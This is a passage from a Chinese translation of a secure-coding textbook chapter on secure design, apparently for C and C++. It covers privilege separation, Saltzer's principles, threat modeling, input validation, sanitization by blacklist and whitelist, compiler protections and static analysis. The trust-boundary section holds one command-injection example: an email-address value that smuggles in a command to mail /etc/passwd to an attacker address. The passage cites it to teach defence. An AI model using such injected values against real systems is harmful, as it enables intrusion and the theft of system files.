- 3. 让不受信任的进程使用 `chroot()` 系统调用将根目录更改为文件系统的受限区域，然后撤销特权。

- 5. 对 `chroot()` (1) 进行调用后，进程发出的后续系统调用会将指定目录视为文件系统根。现在无法访问新根目录树之外的文件和二进制文件。此环境称为 `chroot` 监狱。

大多数任务在复杂的不受信任进程中执行，只有需要特权的操作由受信任进程（保留特权）执行。此方法的好处是，复杂不受信任进程中引入的漏洞的影响仅限于非特权用户的上下文。

此技术由 OpenSSH 安全 shell 实现实现，如图 9.5 [Provos 2003a] 所示。当 SSH 守护进程 (sshd) 启动时，它会将套接字绑定到端口 22 并等待新连接。每个新连接由 fork 出的子进程处理。子进程在其整个生命周期内需要保留超级用户特权，以便为用户创建新的伪终端、在加密密钥被新密钥替换时对密钥交换进行身份验证、在 SSH 会话结束时清理伪终端、创建具有经过身份验证的用户特权的进程，等等。fork 出的子进程充当监视器，并 fork 出一个丢弃所有特权并开始从建立的连接接受数据的从进程。监视器随后等待来自从进程的请求。如果子进程发出不允许的请求，监视器将终止。通过隔离，需要不同特权级别的代码被分离，从而允许对每个部分应用最小特权原则。

![](img/306ff08bf9633cc820247ee762b7c9da_295_0.png)

图 9.5. OpenSSH

尽管这种架构方法可能难以开发，但其优势（尤其是在大型复杂应用程序中）可能非常重要。重要的是要记住，这些新的通信通道增加了新的攻击途径，并应相应地加以保护。在最小通道和特权分离之间需要取得适当的平衡。

安全设计模式是描述或模板，用于描述可应用于多种不同情况的安全问题的通用解决方案。安全设计模式旨在消除将漏洞意外插入代码中，并减轻这些漏洞的后果。与 [Gamma 1995] 推广的设计级模式不同，安全设计模式在广泛不同的具体性级别上解决安全问题，范围从涉及系统高级设计的架构级模式到提供如何实现系统中函数或方法部分的指导的实现级模式。2009 年 CERT 报告 [Dougherty 2009] 列出了通过概括现有最佳安全设计实践并通过将安全特定功能扩展到现有设计模式来推导的安全设计模式，并按其抽象级别分类：架构、设计或实现。

## 安全软件开发原则

尽管仅靠原则不足以进行安全软件开发，但它们可以帮助指导安全软件开发实践。最早的一些安全软件开发原则由 Saltzer 于 1974 年提出，并由他于 1975 年修订 [Saltzer 1974, 1975]。这八项原则今天依然适用，并在此逐字重复。

- 1. 机制简约。保持设计尽可能简单和小巧。
- 2. 故障安全默认。基于许可而非排斥来做出访问决策。
- 3. 完全中介。对每个对象的每次访问都必须检查权限。
- 4. 公开设计。设计不应保密。
- 5. 特权分离。在可行的情况下，需要两把钥匙才能解锁的保护机制比只允许持有单一钥匙的人访问的机制更强健、更灵活。
- 6. 最小特权。系统中的每个程序和每个用户都应使用完成工作所需的最小特权集进行操作。
- 7. 最小共同机制。尽量减少多个用户共享且所有用户都依赖的机制数量。
- 8. 心理可接受性。必须设计人机界面以便于使用，以便用户能够常规且自动地正确应用保护机制。

尽管后续工作在此等基本安全原则的基础上有所发展，但其本质保持不变。结果是，这些原则经受住了时间的考验。

### 机制简约

机制简约是一项众所周知的原则，适用于系统和软件设计的所有方面，尤其与安全相关。特别是，安全机制应相对较小且简单，以便轻松实现和验证（例如，安全内核）。

复杂的设计会增加其实现、配置和使用过程中出现错误的可能性。此外，随着安全机制变得更加复杂，达到可接受保证水平所需的努力会急剧增加。因此，在系统设计上投入更多精力以实现问题的简单解决方案，通常更具成本效益。

### 故障安全默认

基于许可而非排斥来做出访问决策意味着，默认情况下拒绝访问，保护方案会标识允许访问的条件。如果机制未能授予访问权限，则该情况易于检测和纠正。但是，如果机制未能阻止访问，则在正常使用中可能不会注意到该故障。故障安全默认原则在本节末尾关于白名单和黑名单的讨论中很明显。

### 完全中介

完全中介问题如图 9.6 所示。要求对每个对象的访问都必须检查权限，是保护系统的主要基础。它要求必须明确识别每个请求的来源，并授权其访问资源。

![](img/306ff08bf9633cc820247ee762b7c9da_296_0.png)

图 9.6. 完全中介问题

### 公开设计

安全设计不应依赖于潜在攻击者的无知或代码的晦涩难懂。例如，加密系统和访问控制机制应能接受公开审查并仍然保持安全。这通常通过将保护机制与保护密钥或密码解耦来实现。它还有一个额外的优势，即允许对机制进行彻底检查，而无需担心审查者可能会破坏安全措施。公开设计是必要的，因为所有代码都可能被潜在攻击者使用反编译技术或通过检查二进制文件来进行检查。因此，任何基于混淆的保护方案最终都会被揭露。实现公开设计还允许用户验证保护方案是否适合其特定应用程序。

### 特权分离

特权分离通过要求授予权限时满足多个条件来消除单点故障。双因素身份验证方案是特权分离的示例：你拥有的东西和你知道的东西。例如，基于安全令牌和密码的访问方案具有以下属性（假设正确实现）：

- 用户可能拥有弱密码，甚至可能泄露密码，但如果没有令牌，访问方案不会失败。
- 用户可能丢失令牌或令牌被攻击者窃取，但如果没有密码，访问方案不会失败。
- 只有当令牌和密码都落入攻击者手中时，机制才会失败。

特权分离常与基于所需特权设计的由子系统组成的程序相混淆。这种方法允许设计者以更细粒度应用最小特权原则。

### 最小特权

当易受攻击的程序被利用时，利用代码以程序当时拥有的特权运行。在正常运行过程中，大多数系统需要允许用户或程序使用提升的特权执行有限的一组操作或命令。最小特权的一个常用示例是密码更改程序；用户必须能够修改自己的密码，但不得拥有读取或修改包含所有用户密码的数据库的自由访问权限。因此，密码更改程序必须正确接受用户输入，并确保基于额外的授权检查，仅更改该用户的条目。如果程序员在对安全至关重要的程序部分不够谨慎，此类程序可能会引入漏洞。

最小特权原则建议，进程应使用执行安全操作所需的最小权限运行，任何提升的权限都应保持最短时间。这种方法减少了攻击者使用提升的特权执行任意代码的机会。该原则可以通过以下方式实现：

- 授予每个系统、子系统和组件其运行所需的最少特权。
- 获取和丢弃特权，使得在任何给定时间点，系统仅拥有其当前任务所需的特权。
- 如果不需要进一步更改，则丢弃更改特权的特权。
- 设计程序尽早使用特权，理想情况下在与潜在对手（例如用户）交互之前，然后在程序的其余部分丢弃它们。

最小特权的有效性取决于操作环境的安全模型。细粒度控制允许程序员请求执行操作所需的权限，而无需获取可能被利用的多余权限。允许根据需要获取和丢弃权限的安全模型使程序员能够减少利用代码成功获得提升特权的机会窗口。

当然，还必须考虑其他权衡。许多安全模型要求用户授权提升的特权。如果没有此功能，将无法阻止利用代码在获得控制权后重新声明权限。但是，在设计何时需要哪些权限时，必须考虑与用户的交互。

其他安全模型可能允许永久丢弃权限，例如，在用于初始化所需资源之后。在进程无人值守运行的情况下，永久丢弃权限可能更有效。

### 最小共同机制

最小共同机制是一项原则，在某些方面与分布式计算的总体趋势相冲突。最小共同机制原则规定，应尽量减少多个用户共享的机制，因为这些机制代表潜在的安全风险。如果对抗用户设法突破其中一个共享机制的安全性，攻击者可能能够访问或修改其他用户的数据，并可能将恶意代码引入依赖该资源的进程中。这一原则似乎与使用分布式对象为常见数据元素提供共享存储库的趋势相矛盾。

您对此问题的解决方案可能因相对优先级而异。但是，如果您正在设计一个应用程序，其中每个应用程序实例都有自己的数据存储，并且数据不在多个应用程序实例之间或分布式对象系统中的多个客户端或对象之间共享，请考虑设计您的系统，使机制在程序的进程空间中执行且不与其他应用程序共享。





## 心理可接受性

这个原则的现代术语是 _可用性_；它是另一种常与安全性权衡的质量属性。然而，可用性也是一种安全性形式，因为用户错误常常会导致安全漏洞（例如，在设置或更改访问控制时）。US-CERT 漏洞数据库中的许多漏洞都可归因于可用性问题。在缓冲区溢出之后，该数据库中识别出的第二大常见漏洞类别是“安装后的默认配置不安全。”该数据库中记录的漏洞根本原因的其他常见可用性问题包括以下内容：

- 程序难以安全配置或容易配置错误。
- 安装过程会在其他程序中创建漏洞（例如，通过修改权限）。
- 配置过程中会出现问题。
- 错误和确认消息具有误导性。

文档中的可用性问题也可能导致现实世界中的漏洞——包括不安全的示例或错误的描述。总的来说，开发可用系统并进行可用性测试有很多充分的理由，安全性恰好是其中之一。

## 威胁建模

要创建安全软件，有必要预测软件将面临的威胁。了解这些威胁可以适当分配资源。

威胁模型由应用程序架构定义和应用程序场景的威胁列表组成。威胁建模涉及识别关键资产、分解应用程序、识别和分类每个资产或组件面临的威胁、根据风险等级对威胁进行评级，然后开发在设计、代码和测试用例中实施的威胁缓解策略。这些威胁模型应随着软件需求和设计的演变进行审查。不准确的模型可能导致为保护正在开发的系统而投入不足（或过度）的精力。

Microsoft 已定义一种结构化的威胁建模方法 [Meier 2003, Swiderski 2004, Inglisbe 2008]，该方法从应用程序开发的早期阶段开始，并贯穿整个应用程序生命周期。正如 Microsoft 所使用的那样，威胁建模过程包含六个步骤：

- 1. **识别资产。** 识别系统必须保护的资产。
- 2. **创建架构概览。** 记录应用程序的架构，包括子系统、信任边界和数据流。
- 3. **分解应用程序。** 分解应用程序的架构，包括底层网络和主机基础架构设计，为应用程序创建安全配置文件。安全配置文件的目的是发现应用程序设计、实现或部署配置中的漏洞。
- 4. **识别威胁。** 识别可能影响应用程序的威胁，考虑攻击者的目标以及应用程序的架构和潜在漏洞。
- 5. **记录威胁。** 使用模板记录每个威胁，该模板定义了为每个威胁捕获的一组通用属性。
- 6. **评级威胁。** 根据攻击的概率和造成的损害，优先处理构成最大风险的威胁。有些威胁可能不需要采取任何行动，具体取决于将威胁所带来的风险与相应的缓解成本进行比较。

威胁建模过程的输出可供项目团队成员用于了解需要解决的威胁以及如何解决这些威胁。

Microsoft 还开发了一种威胁建模工具[6]，使开发人员或软件架构师能够就其系统的安全设计进行沟通，使用经过验证的方法分析这些设计中的潜在安全问题，并建议和管理安全问题的缓解措施。

6. www.microsoft.com/security/sdl/adopt/threatmodeling.aspx.

## 分析攻击面

系统开发人员必须处理漏洞、攻击和威胁 [Schneider 1999]。如第 1 章所述，威胁是有动机的对手，能够利用漏洞。

软件设计师致力于减少设计中的潜在错误或弱点，但无法保证能识别出所有问题。同样，理解和挫败对手可能需要了解其动机以及所使用的工具和技术——这些在事前显然是不可知的。至少在相对意义上，可能可知的是系统的攻击面。

系统的攻击面是对手进入系统并可能造成损害的一组方式。重点在于可能提供攻击机会的系统资源 [Howard 2003b]。直觉上，系统表面越暴露，就越可能成为攻击目标。改善系统安全性的一种方法是减少其攻击面。这种减少需要分析目标（对手旨在控制或利用以实施攻击的进程或数据资源）、_信道_（通信信息的手段和规则）和 _访问权限_（与每个资源关联的特权）。例如，可以通过限制对资源的访问权限集合来减少攻击面。这是最小权限原则的另一种应用；即，授予特定用户所需资源的最小访问权限。同样，一旦不再需要套接字，关闭套接字也可以减少攻击面，从而减少通信信道。

衡量攻击面的概念在比较类似系统（例如不同的发布版本）时尤其相关。如果向系统添加功能会增加攻击面，这应该是一个有意识的决定，而不是产品演变和不断变化的需求的副产品。

可以通过减少目标、信道和访问权限的类型或实例来减少攻击面。还可以通过加强相对于进程的前置条件和后置条件来减少攻击面，以便仅允许预期的效果。

## 现有代码中的漏洞

当今开发的绝大多数软件都依赖于先前开发的软件组件才能工作。例如，用 C 和 C++ 编写的程序依赖于与编译器或操作系统打包在一起的运行时库。程序通常使用软件库、组件或其他现成的 _现成_ 软件。使用现成软件的一个未宣传的后果是，即使你编写无瑕疵的代码，你的应用程序仍可能易受这些组件中安全缺陷的影响。例如，`realpath()` C 库函数为指定路径返回规范化的绝对路径名。为此，它会展开所有符号链接。但是，`realpath()` 的某些实现包含一个静态缓冲区，当规范化路径长于 `MAXPATHLEN` 时会溢出。其他已知某些实现易受缓冲区溢出影响的常见 C 库函数包括 `syslog()`、`getpass()` 和 `getopt()` 调用系列。

由于这些问题中的许多已经为人所知有一段时间，许多 C 库中现在都有这些函数的修正版本。例如，Linux 的 libc4 和 libc5 实现包含 `realpath()` 中的缓冲区溢出漏洞，但该问题在 libc-5.4.13 中已修复。表面上看，现在使用此函数似乎是安全的，因为问题已得到纠正。但事实真的是这样吗？

现代操作系统通常支持动态链接库或共享库。在这种情况下，库代码不是与可执行文件静态链接的，而是位于程序安装所在的环境中。因此，如果我们假设的设计为与 libc-5.4.13 配合使用的应用程序安装在安装了旧版本 libc5 的环境中，该程序将易受 `realpath()` 函数中的缓冲区溢出缺陷的影响。

一种解决方案是将 _安全_ 库与应用程序静态链接。这种方法允许你锁定正在使用的库实现。但是，这种方法确实有创建更大的磁盘和内存中可执行镜像的缺点。此外，这意味着你的应用程序无法利用可能修复先前未知缺陷（安全性和其他方面）的较新库。另一种解决方案是确保传递给外部函数的输入值保持在对这些函数的所有现有实现都已知安全的范围内。

类似的问题也可能出现在 DCOM、CORBA 等分布式对象系统以及发生运行时绑定的其他组合模型中。

## 安全包装器

系统集成人员和管理员可以通过提供包装器来保护系统免受现成软件组件（例如库）中的漏洞影响，这些包装器会拦截对已知经常被滥用或有故障的 API 的调用。包装器实现 API 的原始功能（通常通过调用原始组件），但会执行额外的验证检查，以确保不会利用已知漏洞。要使此方法可行，需要可执行文件的运行时绑定。针对 Linux 系统实现此技术的缓解方法示例是 Avaya Labs 的 libsafe 库 [Baratoo 2000, Tsai 2001]。

包装器不需要修改操作系统，并可与现有二进制程序一起使用。包装器无法防范未知安全缺陷；如果存在未被包装器拦截的代码部分中的漏洞，系统仍将易受攻击。




一种相关的方法是在受监管的环境中执行不可信程序，该环境通过用户提供的策略被限制为特定行为。这种缓解方法的一个示例是 Systrace 设施。这种方法与安全包装器的不同之处在于，它不防止漏洞被利用，但可以防止利用作者通常尝试的意外次要操作，例如将文件写入受保护位置或打开网络套接字 [Provos 2003b]。

7. 请参阅 www.cit.umich.edu/provos/systrace/。

Systrace 是一种策略强制执行工具，提供了一种监控、拦截和限制系统调用的方法。Systrace 设施充当可执行文件的包装器，引导它们遍历系统调用表。它拦截系统调用，并使用 Systrace 设备通过内核对其进行处理并处理系统调用 [Provos 2003b]。

与安全包装器类似，受监管环境不需要源代码或对受监管程序进行修改。这种方法的一个缺点是，表述不正确的策略很容易破坏受监管程序所需的功能。对于行为不完全被理解的大型复杂程序，管理员可能无法构建准确的策略描述。

## 输入验证

漏洞的常见原因是未经适当验证的用户输入。输入验证需要几个步骤：

- 1. 必须识别所有输入源。输入源包括命令行参数、网络接口、环境变量和用户控制的文件。

- 2. 指定并验证数据。来自所有不可信源的数据必须完全指定，并根据这些规范验证数据。系统实现必须设计为能够处理任何范围或组合的有效数据。在此意义上，有效数据是系统设计和实现所预期的数据，因此不会导致系统进入不确定状态。例如，如果系统接受两个整数作为输入并将这两个值相乘，则系统必须 (a) 验证输入以确保操作不会导致溢出或其他异常情况，或 (b) 准备好处理操作的结果。

- 3. 规范必须涉及限制、最小值和最大值、最小长度和最大长度、有效内容、初始化和重新初始化要求，以及存储和传输的加密要求。

- 4. 确保所有输入都符合规范。使用数据封装（例如，类）来定义和封装输入。例如，不要检查用户名输入中的每个字符以确保它是有效字符，而是定义一个封装该类型输入所有操作的类。应尽早验证输入。不正确的输入并不总是恶意的——通常是意外的。尽早报告错误通常有助于纠正问题。当代码深处发生异常时，并不总是明显原因是无效输入，以及哪个输入超出了范围。

可以使用数据字典或类似机制来指定所有程序输入。输入通常存储在变量中，一些输入最终会作为持久数据存储。要验证输入，必须开发出什么是有效输入的规范。一种良好做法是定义数据和变量规范，不仅适用于所有保存用户输入的变量，也适用于所有保存来自持久存储数据的变量。验证用户输入的需求显而易见；验证从持久存储读取的数据的需求是防范持久存储可能被篡改的一种防御措施。

用于处理 XML、HTML、JPEG 和 MPEG 等标准化且广泛使用的数据格式中数据的可靠、高效且方便的工具现成可用。例如，大多数编程语言都有用于解析 XML 和 HTML 以及操作 JPEG 图像或 MPEG 电影的库。同样，也有著名的例外情况，即用于标准化和广泛使用的数据格式的工具并不总是安全 [Dormann 2009, 2012a; Foote 2011]，因此仔细评估此类工具非常重要。临时数据和非标准数据格式更成问题，因为这些格式通常没有现成的解析、查询、分析或转换工具。在这些情况下，开发人员必须从头开始构建自定义处理工具。这个过程容易出错，并且经常导致引入可利用的漏洞。为应对这些挑战，研究人员已开始开发用于描述和处理临时数据的高级语言。这些语言可用于精确定义临时和非标准数据格式，生成的定义可以被处理以生成可靠的输入解析器，这些解析器可以可靠地处理错误 [Fisher 2010]。

## 信任边界

从理论上讲，如果程序只允许有效输入，并且程序逻辑正确预见并处理了每一种可能的有效输入组合，那么本书中描述的大多数漏洞都将被消除。不幸的是，编写安全程序已被证明是一个难以捉摸的目标。当数据在不同软件组件之间传递时，情况尤其如此。John Viega 和 Matt Messier 提供了一个应用程序示例，该程序从用户处输入电子邮件地址并将地址写入缓冲区 [Viega 2003]：

```
sprintf(buffer, "/bin/mail %s < /tmp/email", addr);
```

然后使用 system() 函数执行缓冲区，该函数将字符串传递给主机环境的命令处理器以执行。当然，风险在于用户将以下字符串作为电子邮件地址输入：

```
bogus@addr.com; cat /etc/passwd | mail some@badguy.net
```

软件通常包含多个组件和库。前面的示例至少包含几个组件，包括应用程序、/bin/mail 和主机环境中的命令处理器。每个组件可能在一个或多个受信任域中运行，这些域由系统架构、安全策略、所需资源和功能决定。

图 9.7 说明了受信任组件以及组件可以采取的步骤，以确保跨越信任边界的任何数据既适当又非恶意。这些步骤可以包括规范化和标准化、输入清理、验证和输出清理。不需要执行所有步骤，但如果执行，则应按此顺序执行。

![](img/306ff08bf9633cc820247ee762b7c9da_301_0.png)

图 9.7. 受信任组件

### 规范化和标准化

规范化是将输入无损地减少到其等效的最简单已知形式的过程。标准化是将输入数据有损地转换为最简单已知（且预期）形式的过程。规范化和标准化必须在验证之前发生，以防止攻击者利用验证例程剥离无效字符，从而构建无效（且可能恶意）的字符序列。此外，请确保仅对完全组装的用户输入执行标准化。绝不要对部分输入进行标准化，或将标准化输入与非标准化输入组合。

例如，POSIX 文件系统提供使用路径表示系统上文件名的语法。路径是一个字符串，指示如何从特定目录（通常是当前工作目录）开始，通过遍历目录直到找到文件来查找任何文件。规范路径既不包含符号链接，也不包含“.”和“..”等特殊条目，这些条目在 POSIX 系统上受到特殊处理。从目录可访问的每个文件都有且只有一个规范绝对路径（即从最顶层的“根”目录开始），以及许多非规范路径。

特别是，复杂子系统通常是接受指定组件命令或指令的字符串数据的组件。传递给这些组件的字符串数据可能包含可触发命令或操作的特殊字符，从而导致软件漏洞。

当数据必须发送到不同受信任域中的组件时，发送者必须通过对跨越信任边界的任何数据进行适当的编码和转义，来确保数据适合接收者的信任边界。例如，如果系统被恶意代码或数据渗透，如果系统的输出得到适当的转义和编码，许多攻击将变得无效。

### 清理

在许多情况下，数据会直接传递到不同受信任域中的组件。数据清理是确保数据符合其传递给的子系统要求的过程。清理还涉及确保数据在跨越信任边界输出时，也符合关于敏感数据泄露或暴露的安全相关要求。清理可能包括通过删除、替换、编码或转义字符来消除输入中的不需要字符。清理可能在输入后发生（输入清理），或在数据跨越信任边界之前发生。




边界（输出清理）。数据清理和输入验证可以共存并相互补充。

本节开头描述的可利用的 `system()` 函数调用的问题在于调用的上下文。`system()` 命令无法得知此请求无效。由于调用进程在此情况下理解上下文，因此调用进程有责任在调用不理解上下文的不同逻辑单元（系统库）中的函数之前清理数据（命令字符串）。这最好通过数据清理来处理。

### 验证

验证是确保输入数据落在预期的有效程序输入域内的过程。例如，方法参数不仅必须符合方法或子系统的类型和数值范围要求，还必须包含符合该方法或子系统所需输入不变量的数据。

### 边界和接口

考虑所有边界和接口非常重要。例如，请考虑图 9.8 所示的简单应用程序架构。清理跨所有系统接口传递的数据非常重要。以这种方式检查和验证交换的数据对于识别和防止探测、窥探和欺骗攻击也很有用。

![](img/306ff08bf9633cc820247ee762b7c9da_302_0.png)

图 9.8. 可利用的接口（来源：[Wallnau 2002]）

白名单和黑名单是数据清理的两种方法。黑名单试图排除无效输入，而白名单要求只接受有效输入。通常推荐白名单，因为并非总是能识别所有无效值，而且白名单在遇到意外输入时会安全失败。

### 黑名单

数据清理的一种方法是将输入字符串中的危险字符替换为下划线或其他无害字符。示例 9.1 包含执行此功能的一些示例代码。危险字符是指在特定上下文中可能产生一些意外或未预料结果的字符。这些字符通常很危险，因为它们指示被调用的子系统执行可用于违反安全策略的操作。例如，我们已经看到，"," 字符在 system() 调用或其他调用 shell 的命令的上下文中可能很危险，因为它允许用户将其他命令附加到字符串末尾。还有其他字符在 SQL 数据库查询或 URL 的上下文中出于类似原因很危险。

### 示例 9.1. 数据清理的黑名单方法

单击此处查看代码图像

```
01 int main(int argc, char *argv[]) {
02    static char bad_chars[] = " ;|&<>`";
03    char * user_data;
04
05    char * cp; /* cursor into example string */
06
07    user_data = getenv("QUERY_STRING");
08    for (cp = user_data; *(cp += strcspn(cp, bad_chars)); )
09       *cp = '_';
10    exit(0);
11 }
```

这种方法的问题是它要求程序员识别所有危险字符和字符组合。如果没有对被调用的程序、进程、库或组件有详细了解，这可能很困难或不可能。此外，取决于程序环境，可能有多种编码或转义输入的方式，这些输入可能在成功绕过黑名单检查后被解释为恶意效果。

### 白名单

数据清理的更好方法是定义可接受字符列表并删除任何不可接受的字符。有效输入值列表通常是可预测的、定义明确的可管理大小的集合。例如，请考虑 Wietse Venema 编写并在示例 9.2 中显示的 `tcp_wrappers` 包。

白名单的好处是程序员可以确定字符串只包含他认为安全的字符。

推荐使用白名单而非黑名单，因为程序员不需要拦截所有不可接受的字符，只需确保识别可接受字符即可。因此，程序员可以较少担心攻击者可能尝试哪些字符来绕过安全检查。

### 示例 9.2. Wietse Venema 编写的 tcp_wrappers 包

单击此处查看代码图像

```
01 int main(void) {
02   static char ok_chars[] = "abcdefghijklmnopqrstuvwxyz\
03   ABCDEFGHIJKLMNOPQRSTUVWXYZ\
04   1234567890-._@";
05
06   char *user_data; /* ptr to the environment string */
07   char *cp; /* cursor into example string */
08
09   user_data = getenv("QUERY_STRING");
10   printf("%s\n", user_data);
11   for (cp = user_data; *(cp += strspn(cp, ok_chars)); )
12      *cp = ' ';
13   printf("%s\n", user_data);
14   exit(0);
15 }
```

### 测试

在实现数据清理和输入验证函数后，测试它们以确保它们不允许危险值非常重要。非法值的集合取决于上下文。可能传递给 shell 或用于文件名的字符串的非法值示例包括空字符串、".."、"..."、以 "/" 或 "." 开头的字符串、任何包含 "~/" 或 "~" 的字符串、控制字符以及任何设置了最高有效位的字符（尤其是十进制值 254 和 255）。同样，您的代码不应检查危险值，但应测试以确保输入验证函数将输入值限制为安全值。

### 9.5. 实现

### 编译器安全特性

C 和 C++ 编译器在类型检查支持方面通常比较宽松，但通常可以提高其检查级别，以便自动检测某些错误。尽可能打开尽多的编译器警告，并修改代码以使其能够干净地通过这些警告编译，并在单独的头文件（.h）中严格使用 ANSI 原型，以确保所有函数调用都使用正确的类型。

对于使用 GCC 进行的 C 或 C++ 编译，至少使用以下编译标志（这些标志会打开大量警告消息），并尝试消除所有警告：

```
gcc -Wall -Wpointer-arith -Wstrict-prototypes -O2
```

使用 -O2 标志是因为某些警告只能通过在更高优化级别执行的数据流分析来检测。您可能还想使用 -W -pedantic 或更专门的标志，例如 -Wstrict-overflow=3，以诊断可能导致边界检查错误的代数简化。

对于使用 Visual C++ 的开发人员，应使用 /GS 选项来启用金丝雀并执行一些堆栈重组以防止常见的利用。这种堆栈重组随着时间的推移而演变。图 9.9 显示了 Visual C++ 中 /GS 标志的演变。Visual Studio 11 中进一步增强了 /GS 选项 [Burrtel 2012]。在审查现有 /GS 机制未涵盖的基于堆栈的损坏案例时，Microsoft 指出，放置不当的空终止符是一个常见问题。例如，在以下程序片段中，ManipulateString() 函数正确地在字符串 buf 的边界内写入数据，但未能跟踪生成的字符串的最终长度 cch：

### /GS 的 2002 版本

| 缓冲区 | 自动变量 | 金丝雀 | EBP | EIP | 参数 |
|---|---|---|---|---|---|

### 2003 Windows server

| 自动变量 | 缓冲区 | 金丝雀 | EBP | EIP | 参数 |
|---|---|---|---|---|---|

### 2005

| 函数指针 | 自动变量 | 缓冲区 | 金丝雀 | EBP | EIP | 参数 |
|---|---|---|---|---|---|---|

图 9.9. Visual C++ 的 /GS 标志

单击此处查看代码图像

```
01 char buf[MAX];
02 int cch;
03 ManipulateString(buf, &cch);
04 buf[cch] = '\0';
```

终止字符串的指令可能会因此在不损坏 /GS 选项安装的 Cookie 的情况下写入字符串缓冲区边界之外。为解决此问题，Visual Studio 在以下生成的汇编代码的第 3 行插入范围验证指令，以防止对内存进行越界写入：

单击此处查看代码图像

```
01 move eax, DWORD PTR _cch$[ebp]
02 mov DWORD PTR $T1[ebp], eax
03 cmp DWORD PTR $T1[ebp], 20 ; 0000014H
04 jae SHORT $LN3@main
05 jmp SHORT $LMAIN@main
06 $LN3@main:
07 call __report_rangecheckfailure
08 $LN4@main:
09 mov ecx, DWORD PTR $T1[ebp]
10 mov BYTE PTR buf$[ebp+ecx], 0
```

粗略地说，编译器在终止字符串之前插入了相当于以下代码片段第 4 到 7 行的代码：

单击此处查看代码图像

```
01 char buf[MAX];
02 int cch;
03 ManipulateString(buf, &cch);
04 if ((unsigned int) cch >= MAX) {
05 __report_rangecheckfailure();
06 }
07 buf[cch] = '\0';
```

SDL 包含许多超出 /GS 范围的建议，编译器可以协助安全软件开发。这些建议范围从特定的代码生成功能（例如使用 strict_gs_check）到与安全相关的编译器警告，以及更一般的建议，即适当地初始化或清理指针 [Burrell 2011]。Visual Studio 2012 添加了一个新的 /sdl 开关，它提供了一种启用此类额外安全支持的单一机制。/sdl 开关会导致 SDL 强制性编译器警告在编译期间被视为错误，并且还启用其他代码生成功能，例如扩展堆栈缓冲区溢出保护的范围以及在一组定义明确的有限场景中初始化或清理指针。/sdl 编译器开关默认处于禁用状态，但可以通过



打开当前项目的属性页，并访问 配置属性 → C/C++ → 常规 选项。

## 仿佛无限范围（AIR）整数模型

仿佛无限范围（AIR）整数模型在第5章第5.6节中有所描述，这是一种编译器增强功能，用于检测保证：整数值要么等同于使用无限范围整数所获得的值，要么会发生运行时异常。尽管基于GCC的初始编译器原型在运行SPECINT2006宏基准测试时，在–O2优化级别下仅显示出5.58%的减速[Dannenberg 2010]，但使用LLVM构建的第二个原型未能复现这些结果。

## 安全-安全 C/C++

要使任何解决方案对软件基础设施的可靠性产生显著影响，必须将方法集成到工作程序员用于构建其应用程序的工具中。但是，仅基于运行时保护方案的解决方案开销很高。Richard Jones 和 Paul Kelly [Jones 1997] 实现了运行时边界检查，大多数程序的开销为5x到6x。Olatunji Ruwase 和 Monica Lam [Ruwase 2004] 扩展了Jones和Kelly的方法以支持更广泛的C程序类，但报告称如果对所有对象强制执行边界，则减速因子为11x到12x；即使仅对字符串强制执行边界，几个重要程序的减速也为1.6x到2x。这些开销对于用于“生产代码”（即部署给最终用户的完成代码）来说过高，这很重要，因为如果边界检查要作为一种安全机制而不仅仅用于调试。Dinakar Dhurjati 和 Vikram Adve 通过使用内存的细粒度分区，为C和C++程序中的数组和字符串提供运行时边界检查，平均运行时开销为12% [Dhurjati 2006]。

编译器生产商构成了软件生产供应链的一个细分市场，与质量工具生产商截然不同。每家硬件公司通常维护若干编译器团队，几家大型软件生产商也是如此。存在几家专业的编译器生产商。此外，还有大量个人和公司组成的社区支持开源GNU编译器集合（GCC）。将这些不同群体加在一起，编译器供应商超过100家。CERT的解决方案是结合静态分析和动态分析，以低开销处理遗留代码。这些方法可用于消除几类重要的漏洞，包括写出对象边界之外（例如，缓冲区溢出）、读取对象边界之外以及任意读/写（例如，野指针存储）[Plum 2005]。例如，缓冲区溢出问题通过静态分析解决可在编译和链接时解决的问题，并通过动态分析使用高度优化的代码序列解决仅在运行时才能解决的问题。CERT正在扩展一个开源编译器，以执行Safe-Secure C/C++分析方法，如图9.10所示。

![](img/306ff08bf9633cc820247ee762b7c9da_305_0.png)

## 静态分析

静态分析器作用于源代码，生成潜在错误或意外运行时行为的诊断警告。有许多面向C和C++程序的商业分析器，包括Coverity Prevent、LDRA、HP Fortify、Klocwork、GrammaTech CodeSonar和PCLint。还有几个优秀的开源分析器，包括ECLAIR，以及由劳伦斯利弗莫尔国家实验室开发的Compass/ROSE工具。GCC和Microsoft Visual C++等编译器（特别是在使用`\analyze`模式时）也可以提供有用的安全诊断。Edison Design Group (EDG) 编译器前端也可用于分析目的。它支持ISO/IEC 14882:2003标准的C++语言以及ISO/IEC 14882:2011标准的许多功能。在命令行选项的控制下，前端还支持ANSI/ISO C（包括C89和C99，以及嵌入式C TR）、C和C++的Microsoft方言（包括C++/CLI）、GNU C和C++以及其他编译器。

8 http://bugseng.com/products/ECLAiR.
9 www.rosecompiler.org/compass.pdf.

静态分析技术虽然有效，但容易产生误报和漏报。在可行的最大范围内，分析器应针对可强制执行的规则既完整又可靠。如果分析器不会给出漏报结果（即能够在整个程序中找到规则的所有违规情况），则认为该分析器是可靠的（针对特定规则）。如果分析器不会发出误报结果或虚假警报，则认为该分析器是完整的。给定规则的可能性在表9.4中概述。

### 表9.4. 完整性和可靠性

| | | 误报 |
| | | Y | N |
| 漏报 | N | 有误报的可靠 | 完整且可靠 |
| | Y | 有误报的不可靠 | 不可靠 |

在最小化误报和漏报方面存在许多权衡。显然，最好两者都最小化，许多技术和算法在某种程度上都能做到两者兼顾。但是，一旦分析技术达到在没有根本性突破的情况下所能实现的效率前沿，就必须在曲线上选择一个点来权衡这两个因素（以及其他因素，如可扩展性和自动化）。对于位于效率前沿、需要最少人工输入并能扩展到大型代码库的自动化工具，漏报和误报之间往往存在张力。

构建处于极端的分析器很容易。分析器可以报告程序中的所有行，并且没有漏报，代价是大量的误报。相反，分析器可以什么都不报告，没有误报，代价是不报告本可以自动检测到的真实缺陷。误报率高的分析器浪费开发人员的时间，他们可能会对结果失去兴趣，因此会错过淹没在噪声中的真实缺陷。漏报数量多的分析器会错过许多本应发现的缺陷。在实践中，工具需要在两者之间取得平衡。

分析器应能够在不过度产生误报的情况下分析代码，即使代码开发时并未预期会被分析。许多分析器提供方法，消除了在每次调用分析器时都需要研究每个诊断的必要性；这是避免浪费精力的重要功能。

静态分析工具可以以多种方式使用。一种常见模式是将工具集成到持续构建/集成过程中。另一种用途是符合性测试，如本节后面所述。

